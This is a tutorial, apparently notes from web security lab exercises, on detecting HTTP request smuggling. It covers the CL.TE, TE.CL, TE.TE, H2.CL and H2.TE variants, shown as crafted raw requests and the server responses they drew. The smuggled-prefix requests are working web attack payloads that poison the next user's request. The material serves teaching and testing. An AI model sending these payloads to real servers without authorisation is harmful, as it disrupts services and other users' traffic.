<h1>How to Identify HTTP Desync Vulnerabilities - FOR EDUCATIONAL PURPOSES ONLY</h1>

Here we will learn how to Identify HTTP Desync using various tehchniques. If the front-end and back-end are vulnerable to HTTP Desync, we can potentially achieve HTTP Request Smuggling.

<h1>Timing Techniques</h1>

<h2>CL.TE Identification Via Timing Technique</h2>

If the front end prefers content-length and the backend prefers transfer-encoding: chunked, then the following request will cause a visible timing delay or server timeout.

[CL.TE Identification Timing Technique REQUEST]

```
POST / HTTP/1.1
Host: 0ab100b904c5e6c582587975007900ff.web-security-academy.net
Transfer-Encoding: chunked
Content-Length: 6

3
abc
X
```

[SERVER RESPONSE - TIMEOUT]

```
HTTP/1.1 500 Internal Server Error
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 125

<html><head><title>Server Error: Proxy error</title></head><body><h1>Server Error: Communication timed out</h1></body></html>
```

In the above request, the front-end (reverse-proxy) prefers the content-length and says 'okay, this request has 6 bytes...so the request ends at the "c"'...and then forwards the request to the back-end without the ending 'X'
character. The back-end (prefering transfer-encoding: chunked) receives the request and says 'okay, time to start reading chunks...the first chunk has 3 bytes...I see the bytes "abc\r\n" but that's only 5 bytes and there is no
0\r\n\r\n terminator or any other chunk sizes...so I'll wait until I get more data, or the 0\r\n\r\n to terminate the chunk'. 

The back-end then waits for a terminator, or another chunk size until the server times out the request. This identifies a CL.TE HTTP Desync scenario

<h2>TE.CL Identification Via Timing Technique</h2>

If the front-end prefers transfer-encoding: chunked and the backend prefers content-length, then the following request will cause a visible timing delay or server timeout

[TE.CL Identification Timing Technique REQUEST]

```
POST / HTTP/1.1
Host: 0a47004703dce3878170ee02001900fb.web-security-academy.net
Transfer-Encoding: chunked
Content-Length: 6

0

X
```

[SERVER RESPONSE - TIMEOUT]

```
HTTP/1.1 500 Internal Server Error
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 125

<html><head><title>Server Error: Proxy error</title></head><body><h1>Server Error: Communication timed out</h1></body></html>
```


Since the front-end server uses the Transfer-Encoding header, it will forward only part of this request, omitting the X. The back-end server uses the Content-Length header, expects more content in the message body,
and waits for the remaining content to arrive. This will cause an observable time delay.


<h1>Differential Responses</h1>

<h2>CL.TE Identification Via Differential Responses</h2>

1. Identify the baseline response for a request:

[Base Line Request]

```
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 14

query=smuggled
```

[RESPONSE]

```
HTTP/1.1 200 OK

...
```

2. Send the following request

[Poisioning the next request]

```
POST / HTTP/1.1
Host: vulnerable-website.com
Transfer-Encoding: chunked
Content-Length: 55

0

GET /fakepath6942031337.txt HTTP/1.1
X-Ignored: X
```

3. Resend the baseline request from step 1 and you should get a 404 error this time because the URL path is poisioned with a nonexistant path from the smuggled data

[Resending the Baseline Request]

```
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 14

query=smuggled
```

[Response]

```
HTTP/1.1 404 Not Found
Content-Type: application/json; charset=utf-8
Set-Cookie: session=IaejSil9GXN3Yd8wEwRfZLV8tFejPt2X; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Connection: close
Content-Length: 11

"Not Found"
```

If the attack is successful, then the last two lines of this request are treated by the back-end server as belonging to the next request that is received. This creates a GET request to a nonexistant path. The ending request looks like this:

```
GET /fakepath6942031337.txt HTTP/1.1
X-Ignored: XPOST / HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 14

query=smuggled
```

<h2>TE.CL Identification Via Differential Responses</h2>

To confirm a TE.CL HTTP Desync vulnerability via differential responses, follow these steps:

1. Identify a baseline response from the server to a request

```
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 14

query=smuggled
```

2. Send the following request

```
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

7b
GET /404 HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 144

x=
0


```

3.  If the attack is successful, then everything from GET /404 onwards is treated by the back-end server as belonging to the next request that is received. This will cause the subsequent "normal" request to look like this:

```
GET /404 HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 144

x=
0

POST / HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 14

query=smuggled
```

Since this request now contains an invalid URL, the server will respond with status code 404, indicating that the attack request did indeed interfere with it.

<h2>TE.TE Identification</h2>

**Timing Delay/Server Timeout**

```
POST / HTTP/1.1
Host: 0aef00110308c685817235e300bf0023.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked
Transfer-Encoding: fakechunked

0

X
```

```
HTTP/1.1 500 Internal Server Error
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 125

<html><head><title>Server Error: Proxy error</title></head><body><h1>Server Error: Communication timed out</h1></body></html>
```

**CAUSE A DIFFERENTIAL RESPONSE**

[REQUEST]

```
POST / HTTP/1.1
Host: 0aef00110308c685817235e300bf0023.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked
Transfer-Encoding: fakechunked

a8
GET /fakepath69420 HTTP/1.1
Host: 0aef00110308c685817235e300bf0023.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
0

```

[RESPONSE 1]

```
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Set-Cookie: session=8x3prwFvSYHmxfPqCnmfdQG2nOtOweOb; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Connection: close
Content-Length: 11421
```

[RESPONSE 2]

```
HTTP/1.1 404 Not Found
Content-Type: application/json; charset=utf-8
Set-Cookie: session=YPwYZs36JnuTx53yWttEh30NXVAvBncb; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Connection: close
Content-Length: 11

"Not Found"
```

<h1>How To Identify HTTP/2 Desync Vulnerabilities - FOR EDUCATIONAL PURPOSES ONLY</h1>

<h2>H2.CL</h2>

**Cause A Differential Response**

[REQUEST]

```
POST / HTTP/2
Host: 0a2f00cd04583971850a5df900b100ff.web-security-academy.net
Content-Length: 0

GET /fakepath6942031337 HTTP/1.1
Host: exploit-0a0200f40406393185c65c6d015d0092.exploit-server.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
```

[RESPONSE 1]

```
HTTP/2 200 OK
Content-Type: text/html; charset=utf-8
Set-Cookie: session=7yhjAVcOEXuXrKkH7HB2JEX5ccezd2BX; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Content-Length: 11910
```

[RESPONSE 2]

```
HTTP/2 404 Not Found
Content-Type: application/json; charset=utf-8
Set-Cookie: session=0hhuGBpTLt3BVFpOmZkWyz24RRi4PqC2; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Content-Length: 11

"Not Found"
```

<h2>H2.TE</h2>

**Cause A Time Delay/Server Timeout**

[REQUEST]

```
POST / HTTP/2
Host: 0a6d00d703b44a528082c66d00840056.web-security-academy.net
Transfer-Encoding: chunked

1
a
```

[RESPONSE]

```
HTTP/2 500 Internal Server Error
Content-Type: text/html; charset=utf-8
Content-Length: 125

<html><head><title>Server Error: Proxy error</title></head><body><h1>Server Error: Communication timed out</h1></body></html>
```

**Cause A Differential Response**

[ATTACK]

```
POST / HTTP/2
Host: 0a6d00d703b44a528082c66d00840056.web-security-academy.net
Transfer-Encoding: chunked

0

GET /fakepath6942031337.txt HTTP/1.1
Host: 0a6d00d703b44a528082c66d00840056.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=1
```

[RESPONSE 1]

```
HTTP/2 200 OK
Content-Type: text/html; charset=utf-8
Set-Cookie: session=1SrmtLsvIwh4eG6sERrZ5IsovDCOkQ74; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Content-Length: 8766
```

[RESPONSE 2]

```
HTTP/2 404 Not Found
Content-Type: application/json; charset=utf-8
Set-Cookie: session=2eUsqUrIttnlK6rPhqmKCYHCGgmbcJS8; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Content-Length: 11

"Not Found"
```
